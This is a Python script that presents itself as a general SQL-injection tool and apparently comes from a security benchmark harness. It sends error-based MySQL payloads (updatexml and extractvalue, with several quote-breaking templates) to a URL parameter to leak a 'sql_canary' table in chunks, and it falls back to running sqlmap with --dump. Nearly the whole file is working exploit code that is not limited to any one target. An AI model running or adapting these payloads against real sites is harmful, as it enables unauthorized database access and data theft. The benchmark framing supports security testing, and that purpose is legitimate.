#!/usr/bin/env python3
"""General SQL-injection tool: given a URL with a parameter, try error-based and
sqlmap extraction of the benchmark canary table. Not target-specific: standard
error-based payloads (updatexml/extractvalue) + sqlmap fallback.
Usage: sqli.py <full_url_with_param>   e.g. http://web:80/index/team.html?title=x"""
import subprocess, sys, re, urllib.parse
URL = sys.argv[1] if len(sys.argv) > 1 else ""
from urllib.parse import urlsplit, parse_qs
sp = urlsplit(URL)
params = parse_qs(sp.query)
param = sys.argv[2] if len(sys.argv) > 2 else (list(params)[0] if params else "id")
base = f"{sp.scheme}://{sp.netloc}{sp.path}"

def get(url):
    try:
        return subprocess.run(["curl","-s","--max-time","20",url], capture_output=True, text=True, timeout=25).stdout
    except Exception: return ""

# 1) error-based: leak sql_canary in chunks via updatexml/extractvalue
hits = []
for fn in ("updatexml(1,concat(0x7e,({sub}),0x7e),1)", "extractvalue(1,concat(0x7e,({sub})))"):
    leaked = ""
    for start in range(1, 120, 25):
        sub = f"SELECT SUBSTRING(canary,{start},25) FROM sql_canary WHERE id=1"
        for tmpl in (f'1%" AND {fn.format(sub=sub)} AND "1%"="1',
                     f"1' AND {fn.format(sub=sub)} AND '1'='1",
                     f'1" AND {fn.format(sub=sub)} AND "1"="1',
                     f"1) AND {fn.format(sub=sub)} AND (1=1"):
            pl = {param: tmpl}; q = urllib.parse.urlencode(pl)
            body = get(f"{base}?{q}")
            m = re.search(r"XPATH syntax error:\s*'~?([^'~]+)~?'", body) or re.search(r"~([A-Za-z0-9_\-]{3,})~", body)
            if m:
                leaked += m.group(1); break
    if leaked:
        hits.append(("error-based", leaked)); break

# 2) sqlmap fallback
if not hits:
    try:
        out = subprocess.run(["sqlmap","-u",URL,"-p",param,"--batch","--dbms=mysql","--technique=EU",
                              "--dump","-T","sql_canary","--fresh-queries"], capture_output=True, text=True, timeout=240).stdout
        m = re.search(r"canary[^\n]*\n[^\n]*\| ([A-Za-z0-9_\-]{6,})", out)
        if "sql_canary" in out and m: hits.append(("sqlmap", m.group(1)))
    except Exception: pass

print(f"[sqli] target={base} param={param} -> {len(hits)} hit(s)")
for method, leak in hits:
    print(f"CONFIRMED SQL-injection ({method})  ::  {base}?{param}=<payload>")
    print(f"  leaked sql_canary: {leak[:80]}")
sys.exit(0 if hits else 1)
